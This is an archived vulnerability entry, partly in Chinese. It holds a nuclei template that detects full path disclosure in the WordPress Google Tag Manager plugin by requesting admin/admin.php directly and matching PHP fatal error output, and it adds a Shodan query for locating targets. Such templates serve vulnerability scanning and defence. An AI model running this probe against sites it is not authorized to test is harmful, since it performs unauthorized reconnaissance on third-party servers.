---
title: 'wp-duracelltomi-google-tag-manager-fpd: WordPress Plugin Google Tag Manager - Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: wordpress
product: WordPress Plugin Google Tag Manager
published: '2026-01-08'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-duracelltomi-google-tag-manager-fpd.yaml
biupoc_url: https://poc.biu.life/ti/sP6ilmrZzMLhEcMIC1u15oXkjvt689j9_QuRCGSt8fAiUCJeezSdoZTzYDuaDzpYcCT1vwsknCJJVuz1NW-cOYcx5TPyqi5-PMpoBdogTLsCw2P85r5Yxad_fmmU6ayFVS97vJqucUekCmteUw
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-duracelltomi-google-tag-manager-fpd.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-duracelltomi-google-tag-manager-fpd.yaml
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-plugin-google-tag-manager-full-path-disclosure_28553
- https://wordpress.org/plugins/duracelltomi-google-tag-manager/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/duracelltomi-google-tag-manager
- https://nvd.nist.gov/vuln/detail/CVE-2022-1961
---

# wp-duracelltomi-google-tag-manager-fpd: WordPress Plugin Google Tag Manager - Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/sP6ilmrZzMLhEcMIC1u15oXkjvt689j9_QuRCGSt8fAiUCJeezSdoZTzYDuaDzpYcCT1vwsknCJJVuz1NW-cOYcx5TPyqi5-PMpoBdogTLsCw2P85r5Yxad_fmmU6ayFVS97vJqucUekCmteUw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：WordPress Plugin Google Tag Manager
- **收录日期**：2026-01-08
- **PoC 状态**：Public

## 描述

WordPress Plugin Google Tag Manager files are publicly accessible without ABSPATH protection, exposing sensitive server path information through PHP error messages when accessed directly.

## PoC

```yaml
id: wp-duracelltomi-google-tag-manager-fpd

info:
  name: WordPress Plugin Google Tag Manager - Full Path Disclosure
  author: DhiyaneshDk
  severity: low
  description: |
    WordPress Plugin Google Tag Manager files are publicly accessible without ABSPATH protection, exposing sensitive server path information through PHP error messages when accessed directly.
  reference:
    - https://wordpress.org/plugins/duracelltomi-google-tag-manager/
  metadata:
    max-request: 1
    verified: true
    shodan-query: html:"/plugins/duracelltomi-google-tag-manager/"
  tags: debug,wordpress,fpd,vuln,duracelltomi-google-tag-manager,wp-plugin

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/duracelltomi-google-tag-manager/admin/admin.php"

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(body, "plugins/duracelltomi-google-tag-manager")'
          - 'contains_all(body, "Fatal error", "Uncaught Error:")'
        condition: and
# digest: 490a00463044021f4d7e3d2bc2b76dbdc61753922f706faf1c6563a3bbcc7fba7574614fadf3b7022100d73bf1145828098706aa66ccc5689b97126a641605d00c6fe9d6f54f7ae17619:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wp-duracelltomi-google-tag-manager-fpd-wordpress-plugin-google-tag-manager-full-path-discl.yaml`](../../pocs/2026/2026_wp-duracelltomi-google-tag-manager-fpd-wordpress-plugin-google-tag-manager-full-path-discl.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-duracelltomi-google-tag-manager-fpd.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-duracelltomi-google-tag-manager-fpd.yaml
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-plugin-google-tag-manager-full-path-disclosure_28553
- https://wordpress.org/plugins/duracelltomi-google-tag-manager/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/duracelltomi-google-tag-manager
- https://nvd.nist.gov/vuln/detail/CVE-2022-1961
